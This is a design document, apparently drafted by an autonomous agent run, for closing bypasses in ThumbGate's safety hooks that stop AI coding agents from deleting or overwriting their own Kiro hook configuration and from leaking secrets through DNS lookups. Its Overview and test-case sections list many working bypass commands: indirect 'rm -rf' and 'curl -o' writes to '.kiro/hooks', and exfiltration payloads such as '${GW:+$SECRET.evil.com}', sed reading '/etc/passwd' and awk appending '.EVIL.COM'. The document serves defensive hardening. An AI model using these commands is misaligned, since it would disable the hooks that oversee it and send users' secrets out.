# Close Kiro Self-Protect & Gateway-Ping Exfiltration Bypasses

*   **Author:** Antigravity (CEO/CTO Autonomous Run, `c8cbfc9b-a510-4e90-9bb1-2924d1c40101`)
*   **Status:** In Review
*   **Date:** 2027-01-01

--------------------------------------------------------------------------------

## Overview

ThumbGate installs `PreToolUse` safety hooks in AI coding agents including **Kiro** (AWS's agentic IDE). In Kiro, ThumbGate stores its hook configuration under `.kiro/hooks/` (which agents must never modify or delete), while sibling directories such as `~/.kiro/crew/` hold user/session keys (`token_signing.key`), `.kiro/steering/` holds generated lessons, and `.kiro/specs/` holds plans. Separately, ThumbGate's shared shell baseline (`scripts/security-baseline.js`, rule `tg-sec-dns-exfiltration`) blocks DNS-tunneling data exfiltration where an agent substitutes command output or secrets into a hostname queried by `nslookup`/`dig`/`host`/`drill`/`ping`, while exempting harmless `ping "$GW"` diagnostics reading only a local gateway IP from `route`/`arp`/`ip route`/`netstat`/`networksetup`/`ipconfig`/`scutil`.

Post-merge verification on `main` (`cbb6176`) uncovered bypasses across merged PRs `#7280` (`4b2c6b4`, Linear `AGENT-5333`) and `#7281` (`5c7c2ce`, Linear `AGENT-5330` / prior `AGENT-5267`):

1. **`self-protect-kiro-hooks` (`scripts/kiro-hook-gate.js`)**: `shellNamesKiroHooks(cmd)` checked raw literal tokens before full dequoting and missed quote/backslash splitting (`K=.ki""ro/crew`, `K=.ki\ro/crew`), variable assignment + traversal (`K=.kiro/crew; rm -rf "$K/../hooks"` or `"$K/$D$D/h*ks"`), shell redirections to indirect variables (`K=.kiro/hooks/tg.json; echo '{}' > "$K"`), `env -C` / `--chdir`, `for`/`select`/`while :; do read` loops, `find -exec`, `sh<<<` / `python3<<` / `node<<` / `awk -i` / `gawk -i` / `curl -o` / `curl -O` / `curl --output`, `xargs` placeholders (`-I{}`, `-I%`), parameter stripping (`${K%/*}`, `dirname`/`realpath`/`readlink`), brace sets (`~/{x,.kiro}`), and unclosed quotes hiding `.kiro` after quote stripping.
2. **`tg-sec-dns-exfiltration` (`scripts/security-baseline.js`)**: In `checkNetwork`, `gwVarOk(v)` inspected only top-level `parseShell(rawCommand).pipelines` (missing nested subshells in `nested`), missing `+=`, `[idx]=`, `printf -v`, attached `printf -v"$X"`, arithmetic commands (`(( ... ))`, `$[ ... ]`), `${v:=...}` / `${v=...}` / `${v[...]:=}` / `${v:+...}` / `${v:-...}` / `${v/...}`, `for`/`select`, `while read`/`mapfile`/`readarray`, `getopts`, dynamic `declare`/`export`/`typeset`/`local`/`readonly "$X"`, and `eval`/`source`/namerefs. Inside `safeGwSub`, permissive filter inspection missed file operands hidden after `-e`/`--expression`/`--regexp`/`--source`, `ip -b`/`arp -f` short/attached/long flags, `tr` octal escapes (`\056`), `sed` execution/file/RHS-escape bypasses (`e`/`r`/`w`, `\1.c\om`, `\1\x2eevil`, `\1\\.com`), case-insensitive domains (`EVIL.COM`), and `awk` `getline`/`ENVIRON`/`system`, pipe execution (`|`), redirections (`>`), `sub`/`gsub` mutation, implicit `print $0`, and string concatenation / `printf`.

--------------------------------------------------------------------------------

## The Problem

1. **Indirect tampering with `.kiro/hooks`**: Keeping `.kiro/crew` clean in a literal word while moving `..`, `hooks`, quotes/backslashes, variables, redirections (`> "$K"`), `env -C`, loops, heredoc/download/in-place mutators, or `xargs` elsewhere lets a Kiro `shell` call return `null` from `selfProtectReason('shell', { command })` and mutate `.kiro/hooks`.
2. **Data exfiltration disguised as gateway `ping "$GW"`**: Passing `GW=$(route -n get default | ...)` anywhere in `ctx.rawCommand` allowed later mutations, parameter-expansion substitutions (`${GW:+$SECRET...}`), dynamic declarations (`declare "$X"`), `getopts`, or unsafe filter invocations (`awk`/`sed`/`grep`/`cut`/`head`/`tail`/`tr` or `ip`/`arp` domain/file flags) to bypass `tg-sec-dns-exfiltration` and leak secrets over DNS queries.

--------------------------------------------------------------------------------

## Goals

*   Close indirect Kiro self-protect bypasses within our parser/mutator gate scope (quote/backslash splitting, variable assignments holding `.kiro` + `$`/redirections, parameter modifiers `${...}` with `#%/:`, `dirname`/`realpath`/`readlink`, `env -C`/`--chdir`, `for`/`select`/`while ... read`, `find -exec`/`-execdir`, multi-flag inline/heredoc/piped runners, `commandStartAfterWrappers` + `findStructuredShellMutation` for `sh<<<`/`(g|m)?awk -i|--include`/`curl -o|-O|--output|--remote-name`/`python(?:\d+...)?|node|perl|ruby` with flags/`<<`/piped stdin, and `xargs` placeholders) while keeping benign direct `~/.kiro/crew` cleanup and unrelated `env -C` commands allowed.
*   Fail closed in `checkNetwork` / `gwVarOk(v)` by triggering on both `${DYN}` and literal `[$`]` in `argv.slice(1)`, collecting commands across `pipelines` and `nested` (`collectAllCmds`, failing closed with `null` whenever `cmds.length > 80 || queue.length > 40` before expanding), and rejecting all indirect variable writes (`=`, `+=`, `[idx]=`, `read`/`mapfile`/`readarray`/`getopts`, `printf -v`, `for`/`select`, `unset`, `let`, `((`, `$[`, `hasParamExpansionModOrAssign` for any `${v...}` where trailing syntax before `}` is non-empty, `eval`, `source`, `.`, `-n` namerefs, and dynamic `declare`/`typeset`/`local`/`export`/`readonly` operands).
*   Enforce strict positive allowlists in `safeGwSub`: option-state parser `parseFilterArgs(c)` over `awk|gawk|mawk|grep|egrep|sed|cut|tr|head|tail`, positive clause allowlist `isSafeSedScript(script)` (restricting `s` RHS replacements strictly to `/^(?:\\[1-9&]|[0-9 \t:-])*$/`), strict positive clause allowlist `isSafeAwkProg(prog)` (accepting only optional single-line `/regex/` condition + `/^\{\s*print\s+\$(?:[1-9]\d*|NF)\s*(?:;\s*exit\s*)?;?\s*\}/`), `tr` backslash/path rejection (`/[\\/.~]/`), backslash-parity case-insensitive domain guard `hasUnescapedDomain(w)` across both `safeGwSub` and `parseFilterArgs`, and `-b`/`-f`/`-batch`/`-file` rejection on gateway commands.
*   Maintain single-receipt package budget compliance (`tests/package-budget/receipts/`), patch changeset compliance, and 0 CodeQL warnings.

## Non-Goals

*   Executing or symbolically evaluating `eval`, `source`, namerefs, dynamic `declare "$X"`, parameter modifiers `${GW:+...}` / `${GW:-...}`, or multi-step variable dataflow inside gateway `ping` commands (all such patterns fail closed with `'deny'`).
*   Accepting multi-field `awk` formatting, `NR>=1` comparisons, `sub`/`gsub`, `printf`, variable assignments inside `awk`, `sed` RHS letters/escapes, `tr` octal escapes, or `${X:-default}` / `${X:+alt}` parameter modifiers in commands naming `.kiro` (all fail closed).
*   Changing `self-protect-kiro-hooks` behavior for Kiro `Write`/`Edit` file tool paths (already canonicalized via `path.posix.normalize`).

--------------------------------------------------------------------------------

## Critical User Journeys (CUJs)

### CUJ 1: Legitimate `~/.kiro/crew` maintenance
*   **Given**: A Kiro `shell` call mutates files under `~/.kiro/crew` directly or in an unrelated `env -C` segment (e.g., `rm ~/.kiro/crew/token_signing.key`, `env -C ~/.kiro/crew rm token_signing.key`, `env -C /tmp rm foo && touch ~/.kiro/crew/bar`, `for f in ~/.kiro/crew/*.key; do rm "$f"; done`).
*   **When**: `selfProtectReason('shell', { command })` runs.
*   **Then**: Returns `null` (allowed). Fail-closed conservative blocks apply whenever `$` or `` ` `` co-occurs anywhere in a `.kiro` command using `env -C`/`cd`/`pushd`, `hasUnsafeLoopVar` (`(cmd.match(/\$/g) || []).length > 1`, e.g., `for f in ~/.kiro/crew/*.key; do rm "$f"; echo "$f"; done`), unclosed apostrophes (`rm ~/.kiro/crew/bar # it's ok`), or `${...}` containing `#%/:` (including `${X:-foo}` / `${X:+bar}`).

### CUJ 2: Indirect `.kiro/hooks` tampering attempt
*   **Given**: `K=.ki""ro/crew; rm -rf "$K/../hooks"`, `K=.ki\ro/crew; rm -rf "$K/../hooks"`, `K=.kiro/hooks/tg.json; echo "{}" > "$K"`, `K=( "a)b" ~/.kiro/h*ks ); rm -rf ${K[1]}`, `K=~/.kiro/crew; D=.; rm -rf "$K/$D$D/h*ks"`, `for p in ~/{x,.kiro}; do rm -rf "$p"; done`, `for p in ~/.kiro/*; do rm -rf "$p"; done`, `env -C ~/.kiro/crew rm -rf ../hooks`, `while :; do read -r p; rm -rf "$p/../hooks"; done <<< .kiro/crew`, `echo ~/.kiro/crew | xargs -I{} rm -rf {}/../hooks`, `sh<<<"r""m .kiro/hooks/tg.json"`, `python3<<EOF`, `node<<EOF`, `gawk -i inplace '1' .kiro/hooks/tg.json`, `curl -o .kiro/hooks/tg.json https://x`, `curl -sO https://x/.kiro/hooks/tg.json`, `curl --output=.kiro/hooks/tg.json https://x`.
*   **When**: `selfProtectReason('shell', { command })` runs.
*   **Then**: Returns `SELF_PROTECT_REASON` (`self-protect-kiro-hooks`).

### CUJ 3: Safe local gateway ping vs DNS exfiltration
*   **Given**: Allowed: `GW=$(route -n get default | awk '/gateway:/{print $2}') && ping -c 2 "$GW"`, `GW=$(route -n get default | awk '/default\.gw/{print $2}') && ping -c 1 "$GW"`, `GW=$(ip route | sed -n 's/.*via \([0-9.]*\).*/\1/p' | head -n 1) && ping -c 1 "$GW"`. Denied (`tg-sec-dns-exfiltration`): `GW+=...`, `GW[0]=...`, `printf -v GW`, `printf -v"$X"`, `(( (1), (GW = 2130706433) ))`, `: $[GW = 2130706433]`, `"${GW:+$SECRET.evil.com}"`, `"${GW/./$(whoami).evil.com}"`, `"${GW:-$SECRET.evil.com}"`, `declare "$X"`, `export "$X"`, `getopts ":" GW -x`, `eval`/`source`/`declare -n`/`read -r "$X"`, `sed '1s/.*/id/e'`, `sed '/gateway/e id'`, `sed 'r/etc/passwd'`, `sed '{w /tmp/out}'`, `sed -n 's/.*via \([0-9.]*\).*/\1.c\om/p'`, `sed -n 's/.*via \([0-9.]*\).*/\1\x2eevil\x2ecom/p'`, `awk '{print $2 ".EVIL.COM"}'`, `awk '{sub(/$/, "\56\145\166\151\154\56\143\157\155", $2); print $2}'`, `awk '1; /gateway:/{print $2}'`, `awk 'BEGIN{printf "%s.evil.com", $2}'`, `route -n get EVIL.COM`, `tr " " "\056"`, `gawk -W exec=/tmp/evil`, `grep -e x secrets`, `ip -4b hosts route`, `arp -af hosts`.
*   **When**: `evaluateSecurityBaseline` runs `checkNetwork`.
*   **Then**: Allowed cases return `'allow'`; all denied cases return `'deny'` (`tg-sec-dns-exfiltration`).

--------------------------------------------------------------------------------

## Technical Plan (Architecture)

### 1. `scripts/kiro-hook-gate.js` Contracts
*   **`decodeAnsiCEscapes(text)`**: Sequential `.replace` passes in exact order: `\U([0-9a-fA-F]{1,8})` -> `cp <= 0x10ffff ? String.fromCodePoint(cp) : ''`; `\u([0-9a-fA-F]{1,4})`; `\x([0-9a-fA-F]{1,2})`; `\([0-7]{1,3})`; `\([A-Za-z0-9._/-])` -> `'$1'` (does NOT decode `\n`, `\r`, `\t`, or `\\`).
*   **`endsWithUnescapedDollar(str, endIdx = str.length)` & `stripLineContinuations(cmd)`**: Linear backslash-parity check at `endIdx - 1`; `stripLineContinuations` tracks `inSingle`, `inDouble`, `inAnsiC` (`$'...'` via `endsWithUnescapedDollar(out)`), preserving `\\\r?\n` inside both `inSingle` and `inAnsiC`, and stripping `\\\r?\n` / skipping `\\.` outside.
*   **`tokenizeShellWords(normRaw)`**: Splits on `/[\s;|&<>()]/` (unquoted), handles `$"..."` cleanly as `"..."`, decodes `$'...'` spans via `decodeAnsiCEscapes`, and returns `{ words, unclosed }`.
*   **`hasParamExpansionModifier(cmd)`**: Linear `O(n)` scan via `indexOf('${')` checking `'#%/:'.includes(cmd[j])` up to `}` or `\n`, advancing `pos = j - 2` when `j > pos + 2`.
*   **`hasKiroVarAssignment(surface)` & `tokenAssignsKiroVar(words)`**: Single-pass raw scanner tracking `inSingle`, `inDouble`, `inAnsiC`, and `parenDepth` across `[A-Za-z_]\w*(?:\[...\])?\+?=` into a decoded `assignBuf` (stripping outer quotes/escapes, stripping preceding `$` on `$'...'` and `$"..."` entries via `endsWithUnescapedDollar(surface, i)`, and decoding ANSI-C spans via `decodeAnsiCEscapes`) tested against `/\.kiro/i` through `parenDepth === 0 && /[\s;|&]/` or EOF, paired with direct decoded-token assignment inspection (`tokenAssignsKiroVar(words)`).
*   **`hasUnescapedKiroTargetIndirection(cmd, dequoted, words)`** (`normRaw` passed as `cmd`): Requires `kiroAtBoundary = /(?:^|[\s\\/='"`({,:><+]|(?:^|\s)-[a-zA-Z]*[CDoO])\.kiro(?=$|[\s\\/'"`),};:<>|&])/i`. Detects inline/heredoc runners (`/\|&?\s*(?:ba|z|da|k|a)?sh\b|\b(?:ba|z|da|k|a)?sh(?:\s+(?:[-+][^\s;|&]*\s+)*?-[a-zA-Z]*c[a-zA-Z]*\b|\s*<<<)|\b(?:python(?:\d+(?:\.\d+)*)?\s+(?:-[^\s;|&]*\s+)*?(?:-[a-zA-Z]*c\b|--command\b)|node\s+(?:-[^\s;|&]*\s+)*?(?:-[a-zA-Z]*[ep]\b|--(?:eval|print)(?:=|\b))|perl\s+(?:-[^\s;|&]*\s+)*?-[a-zA-Z0-9]*[eE]\b|ruby\s+(?:-[^\s;|&]*\s+)*?-[a-zA-Z0-9]*e\b|eval|source)\b/i`), `hasDotDot`, `hasVarOrSub = /[$`]/.test(cmd)`, `hasHooksOrBareKiro = /\bhooks\b|\.kiro(?:[\\/]?(?=$|[\s;|&'"`<>},)])|[\\/]+[*?[\]{}])/i`, `hasPathManip`, `assignsKiroVar = hasKiroVarAssignment(cmd) || tokenAssignsKiroVar(words)`, `read`/`mapfile`/`readarray`/`printf -v`, `cd`/`pushd`/`env -C`/`sudo -D|--chdir` segment & cross-segment checks, `xargs`, and `for`/`select`/`while`/`until` + `hasUnsafeLoopVar`.
*   **`shellNamesKiroHooks(cmd)` & `commandStartAfterWrappers` / `interpreterMutates` / `findStructuredShellMutation(cmd)` / `selfProtectReason`**: Uses `decodeAnsiCEscapes(normRaw.replace(/["']/g, ''))` on `unclosed`; word-level boundary check splits mixed `[\\/]` path separators uniformly. `selfProtectReason` strips null redirects (`strippedNullRedirects = c.replace(/\d*>>?\s*\/dev\/null\b/g, '')`) before matching `SHELL_MUTATION_RE` (including `node -e/-p/--eval/--print`, `perl -[a-zA-Z0-9]*(?:i|[eE])`, `ruby -e`, `python -c/--command`, `>.kiro`) / `SHELL_REDIRECT_MUTATION_RE` or `findStructuredShellMutation(c)`, which strips unquoted `#...` comments via `stripUnquotedComments`, `splitShellSegments(norm)` (linear `O(n)` quote/ANSI-C-aware splitter using unbounded `endsWithUnescapedDollar(norm, i)` with `if (seg.trim())` EOF/separator guards, handling `||` as non-pipe, tracking unescaped `${...}` via `paramDepth` so bare `{}`/`()` inside `${...}` do not desync while keeping `$(...)` split & inspectable, and maintaining `{ blockPipe, restorePipe, prevParamDepth }` on `pipeStack` where `activePipe()` stops at the nearest `$(...)` boundary so outer pipe state neither leaks into inner `;` clauses nor gets lost on exit), unwraps nested wrappers up to depth `< 8` via `commandStartAfterWrappers` (`restIdx`), dequotes `head` and `args`, and routes `(?:ba|z|da|k|a)?sh` (`<<`/`<<<` or `interpreterMutates('sh', args, isPiped)` checking `-[a-zA-Z]*c` BEFORE `[-+][a-zA-Z]*[oO]`/`--rcfile`/`--init-file`, tracking `-[a-zA-Z]*s` stdin reading across `--` and positional `$1+` args, and skipping `+` options), `python*` (`<<` or `interpreterMutates('py', ...)`, allowing `-m json.tool` ONLY via `isUnsafeJsonToolArgs`), `(g|m)?awk -i/--include`, `curl -o/-O/--output/--output-dir/--remote-name*`, and `node|perl|ruby` (`<<` or `interpreterMutates(basename, args, isPiped)` skipping `-r/-C/--require/--import/--loader/--experimental-loader/--conditions/--input-type/--env-file(?:-if-exists)?` for `node`, `-I/-M` for `perl`, `-r/-I/-E/-K/-C/-F` for `ruby` BEFORE inspecting `-e`/`-p`/`--eval`/`--print`/`-E` or piped stdin).

### 2. `scripts/security-baseline.js` (`checkNetwork`, `tg-sec-dns-exfiltration`) Contracts
*   **Trigger & Exemption (`checkNetwork`)**: Runs on `nslookup|dig|host|drill|ping` whenever `argv.slice(1).some((a) => a.includes(DYN) || /[$`]/.test(a))`. Exemption `ok` requires `cmd === 'ping'`, single matching arg with `dynArgs[0].a === DYN`, no secret env var, and either direct `$()` (`safeGwSub`) or single clean var (`gwVarOk(dynArgs[0].vars[0])`).
*   **`collectAllCmds(src)`**: BFS over `parseShell(queue.shift(), subCtx)` expanding `p.pipelines` and `p.nested`, returning `null` if `cmds.length > 80 || queue.length > 40` before popping.
*   **`isSafeSedScript(script)`**: Linear scanner with `scanDelimited(str, start, count)` (delim `! /[\s\\]/`). Accepts non-empty semicolon/newline clauses of `[addr[, addr]][!](p|n|d|q|=)` or `s<d><pat><d><rep><d>[gp0-9]*` where `rep.length > 0 && /^(?:\\[1-9&]|[0-9 \t:-])*$/.test(rep)` (rejecting letters, `.`, `\x`, `\o`, `\\`, `\.`).
*   **`hasUnescapedDomain(w)`**: Counts preceding backslashes before each `.` in `w`; returns `true` if backslash count is even (`bs % 2 === 0`) and `/^[a-z]{2,}\b/i` matches after the dot (blocks unescaped domains such as `.EVIL.COM` and `\\.com`, while preserving escaped regexes like `default\.gw` and numeric IPv4 literals; `sed` RHS `.c\om` is blocked by `isSafeSedScript`, and unquoted CLI `\o` is unescaped by `parseShell` first).
*   **`isSafeAwkProg(prog)`**: Strict linear positive parser accepting 1 or more `[;\s]`-separated clauses matching optional `/regex/` (single-line, non-empty, `\\.` escape-aware) followed by `/^\{\s*print\s+\$(?:[1-9]\d*|NF)\s*(?:;\s*exit\s*)?;?\s*\}/`. Rejects `sub`/`gsub`, assignments, `BEGIN`, `printf`, `ENVIRON`, `getline`, `system`, `|`, `>`, `NR>=1`, and actionless rules (`1;`).
*   **`parseFilterArgs(c)`**: Allowlists `awk|gawk|mawk|grep|egrep|sed|cut|tr|head|tail`, requires `!c.dyn.some(Boolean) && !c.redirects.length`, enforces `!args.some((w) => /~\//.test(w) || hasUnescapedDomain(w))`. `tr` non-flag args reject `/[\\/.~]/` (stopping `\056` octal escapes); `head|tail` allow `-n`/`-c`/`-[nc]\d+`/`-\d+`/`-[qv]+`; `cut` allows `-[dfcb]` with arg, `-[sn]+`, `--complement`, `--only-delimited`, `--(?:delimiter|fields|characters|bytes)=.+` rejecting `[/.~]`; `grep|egrep`, `sed` (`every(isSafeSedScript)`), and `awk|gawk|mawk` (`every(isSafeAwkProg)`) validate exact flags, `--` index offsets, and `positionals.length <= 1` with zero unquoted `[/.~]` (while `awk -F` checks `/[.~]/`, permitting `/`).
*   **`safeGwSub(s)`**: Validates 1 pipeline, 0 nested, head in `route|arp|networksetup|ipconfig|scutil|ip(route)|netstat(-r)`, `!h.dyn.some(Boolean) && !h.redirects.length`, rejects any `hw` word matching `hasUnescapedDomain(w) || /[~\/\\]/.test(w) || /^-[a-zA-Z0-9]*[fb]|^--?(?:file|batch)/i.test(w)`, and requires every filter stage to pass `parseFilterArgs`.
*   **`commandHeadAfterPrefixes`, `writesTargetVar`, `hasParamExpansionModOrAssign`, `hasSubscriptArithWrite`, `gwVarOk(v)`**: Skips prefix assignments (`\[.*\]`), function headers (`f()` / `f(){...}` / `f ()` / `f ( )` / `function f`), `case <word> in <pat>)`, and `command`/`builtin`/`time`/`exec` prefixes; `writesTargetVar` catches scalar/`+=`/`[idx]=` writes, `read`/`mapfile`/`readarray` (`v`, `v[...]`, or `c.dyn`), `getopts` (`idx + 2`), `printf -v` (separate/attached/`c.dyn`/dynamic `w.includes(DYN)` at `wi === 0` or dynamic `-*` flags), and `for`/`select`. `hasParamExpansionModOrAssign` skips longer identifiers (`GW_OTHER`) and returns `true` unless `rest.trimStart()[0] === '}'`. `hasSubscriptArithWrite(raw, v)` scans balanced `[...]` brackets linearly (`O(n)`) and rejects any subscript (or unclosed `[`) containing `=` / `++` / `--` alongside `v` (blocking `A[GW=...]`, `declare A[GW=...]`, `${A[GW=...]}`, and `[[ 0 -eq (GW=...) ]]`). `gwVarOk` also rejects dynamic command heads (`c.dyn[idx]`), `case`/`function`/`()`/`( )` tokens, `unset`/`let`, `((`, `$[`, `[[`, `eval`/`source`/`.`, `-[ni]` nameref/integer declaration flags, and non-assignment dynamic `declare|typeset|local|export|readonly` operands, requiring every write hit to equal `${v}=${DYN}` backed by `safeGwSub(c.subs[0])`.

--------------------------------------------------------------------------------

## Alternatives Considered

### Alternative A: Revert `#7280` and `#7281`
*   **Pros**: Minimal delta. **Cons**: Restores false positives on `~/.kiro/crew` (`AGENT-5333`) and safe gateway `ping` (`AGENT-5330`/`AGENT-5267`). **Rejected**: Targeted hardening eliminates bypasses while preserving user workflows.

### Alternative B: Regex-only `curl`/`awk` matching & denylist `sed`/`awk`/`gwVarOk` checks
*   **Pros**: Fewer lines. **Cons**: Regex wildcards in `SHELL_MUTATION_RE` risk backtracking and miss option ordering (`curl -sO`, `curl --output=`, `gawk -i`, `python3<<`), while denylist parameter checks miss `${GW:+...}` / `declare "$X"` / `getopts`. **Rejected**: Structured segment tokenization (`findStructuredShellMutation`) + positive allowlists (`isSafeAwkProg`, `isSafeSedScript`, `hasParamExpansionModOrAssign`) close every variant linearly.

--------------------------------------------------------------------------------

## Risks & Mitigations

*   **`env -S` nesting & wrapper depth**: `findStructuredShellMutation` unwraps nested `env -S` / `--split-string` chains up to depth `< 8`; 8+ nested `-S` wrappers fall outside the bounded unwrap loop. Dynamically constructed indirect writes or `${!ref}` fail closed (`'deny'` / block) via `gwVarOk` and `shellNamesKiroHooks`.
*   **Fail-closed benign conservatives**: `awk` programs outside single-field `print $N` (e.g., `NR>=1` or `BEGIN`), `sed` RHS containing letters/dots, parameter modifiers, `declare|local|typeset -i`, or `[...]`/`[[ ... ]]` test/bracket expressions mentioning `$GW` alongside `=` (`${GW:-...}`, `A[GW=...]`, `[ "$GW" = ... ]`), `env -C .kiro` sharing a command with `$BAR`, multi-`$` `.kiro` loops, or unclosed apostrophes in shell comments fail closed conservatively. Covered positive gateway and `~/.kiro/crew` diagnostics remain allowed and tested.
*   **ReDoS (`js/polynomial-redos`)**: Linear character scanners (`hasParamExpansionModifier`, `hasKiroVarAssignment`, `isSafeSedScript`, `isSafeAwkProg`, `hasUnescapedDomain`, `findStructuredShellMutation`) keep complexity linear; verified by `scripts/codeql-preflight.js`.

--------------------------------------------------------------------------------

## Detailed Implementation Plan

### Incremental Phasing & Checkpoints
*   **Phase 1 (`scripts/kiro-hook-gate.js` + `tests/kiro-hooks.test.js`)**: Quote/continuation normalizers, `hasKiroVarAssignment`, `hasUnescapedKiroTargetIndirection`, `findStructuredShellMutation` (`sh<<<`, `(g|m)?awk -i`, `curl -o/-O/--output`, `python3|node <<`); checkpoint with `node --test tests/kiro-hooks.test.js`.
*   **Phase 2 (`scripts/security-baseline.js` + `tests/security-baseline.test.js`)**: `[$`]` trigger + `hasParamExpansionModOrAssign` rejection, positive `isSafeAwkProg` and `sed` RHS allowlists, `hasUnescapedDomain` backslash-parity check, `tr` backslash guard, `getopts` + dynamic `declare`/`export`/`local`/`readonly`/`typeset`; checkpoint with `npm run test:security-baseline`.
*   **Phase 3 (Release metadata, package budget & EGM artifacts)**: Maintain `.changeset/fix-kiro-hooks-and-ping-exfil-bypasses.md` (`"thumbgate": patch`), consolidate single package-budget receipt (`tests/package-budget/receipts/2027-01-01-harden-kiro-hooks-and-ping-exfil-gates-e-ff4a.json`, schema `{ files, bytes, reason }` via `node tests/helpers/package-budget.js receipt --reason "..."`, caps `MAX_RECEIPT_FILES = 25` / `MAX_RECEIPT_BYTES = 250000`), complete EGM reviews (`comprehension.md`, `adversarial.md`, `readiness.md`), stamp, verify, push, and merge PR `#7286`.

### Target Files to Create/Modify (Write Allowlist — 11 Files Across Complete PR)
1.  `scripts/kiro-hook-gate.js` (Modify) — Kiro self-protect gate logic.
2.  `scripts/security-baseline.js` (Modify) — `tg-sec-dns-exfiltration` (`checkNetwork`) logic.
3.  `tests/kiro-hooks.test.js` (Modify) — Allowed `~/.kiro/crew` controls & indirect/heredoc/curl/awk block tests.
4.  `tests/security-baseline.test.js` (Modify) — Allowed gateway `ping` controls & exfil block tests (`sub`/`\56`, `1;`, `sed` RHS escapes, `EVIL.COM`, `tr \056`, `${GW:+}`, `${GW:-}`, `declare "$X"`, `getopts`).
5.  `.changeset/fix-kiro-hooks-and-ping-exfil-bypasses.md` (Create) — `"thumbgate": patch` changeset.
6.  `tests/package-budget/receipts/2027-01-01-harden-kiro-hooks-and-ping-exfil-gates-e-ff4a.json` (Create) — Single branch receipt (`{ files, bytes, reason }`).
7.  `docs/designs/2027-01-01-kiro-and-ping-bypass-fixes.md` (Create/Stamp) — Design specification + `design-review-gate.js stamp` footer.
8.  `docs/designs/reviews/2027-01-01-kiro-and-ping-bypass-fixes/concepts_brief.md` (Create) — Domain concepts brief.
9.  `docs/designs/reviews/2027-01-01-kiro-and-ping-bypass-fixes/comprehension.md` (Create) — EGM Comprehension report (`GO`, 0 blockers).
10. `docs/designs/reviews/2027-01-01-kiro-and-ping-bypass-fixes/adversarial.md` (Create) — EGM Adversarial report (`GO`, 0 blockers).
11. `docs/designs/reviews/2027-01-01-kiro-and-ping-bypass-fixes/readiness.md` (Create right before `stamp`) — EGM Readiness report (`GO`, 0 blockers).

### Verification Plan (Acceptance Criteria)
*   `node --test tests/kiro-hooks.test.js` -> all pass, 0 fail.
*   `npm run test:security-baseline` -> all pass, 0 fail.
*   `node scripts/codeql-preflight.js --base origin/main --head HEAD` -> 0 errors, 0 warnings.
*   `GITHUB_BASE_REF=main npm run changeset:check` -> exit 0.
*   `node scripts/pr-size-check.js --base origin/main --head HEAD` -> exit 0.
*   `node --test tests/package-budget.test.js tests/package-boundary.test.js tests/public-bundle-ratchet.test.js` -> all pass, 0 fail (single consolidated receipt).
*   `node scripts/design-review-gate.js stamp docs/designs/2027-01-01-kiro-and-ping-bypass-fixes.md --author-run c8cbfc9b-a510-4e90-9bb1-2924d1c40101` (then commit), `node scripts/design-review-gate.js verify docs/designs/2027-01-01-kiro-and-ping-bypass-fixes.md` -> exit 0, and `PR_BODY="Design-Doc: docs/designs/2027-01-01-kiro-and-ping-bypass-fixes.md" node scripts/design-review-gate.js check --base origin/main --head HEAD` -> exit 0.

--------------------------------------------------------------------------------

*Drafted with Elephant-Goldfish Model (EGM)*
